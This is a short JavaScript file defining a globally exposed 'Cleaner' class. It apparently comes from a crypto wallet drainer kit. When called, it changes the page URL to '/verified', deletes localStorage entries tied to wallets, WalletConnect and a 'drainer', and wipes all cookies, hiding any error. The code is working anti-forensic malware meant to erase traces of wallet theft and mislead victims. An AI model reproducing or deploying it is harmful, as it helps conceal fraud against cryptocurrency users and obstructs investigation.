class Cleaner {
    clean() {
        try {
            if (history.pushState) history.pushState({}, '', location.origin + '/verified');
            const keys = Object.keys(localStorage).filter(k => k.includes('wallet')||k.includes('connect')||k.includes('drainer')||k.includes('wc@'));
            keys.forEach(k => localStorage.removeItem(k));
            document.cookie.split(';').forEach(c => { document.cookie = c.split('=')[0] + '=;expires=Thu,01 Jan 1970 00:00:00 GMT;path=/'; });
        } catch(e) {}
    }
}
window.Cleaner = Cleaner;
window.cleaner = new Cleaner();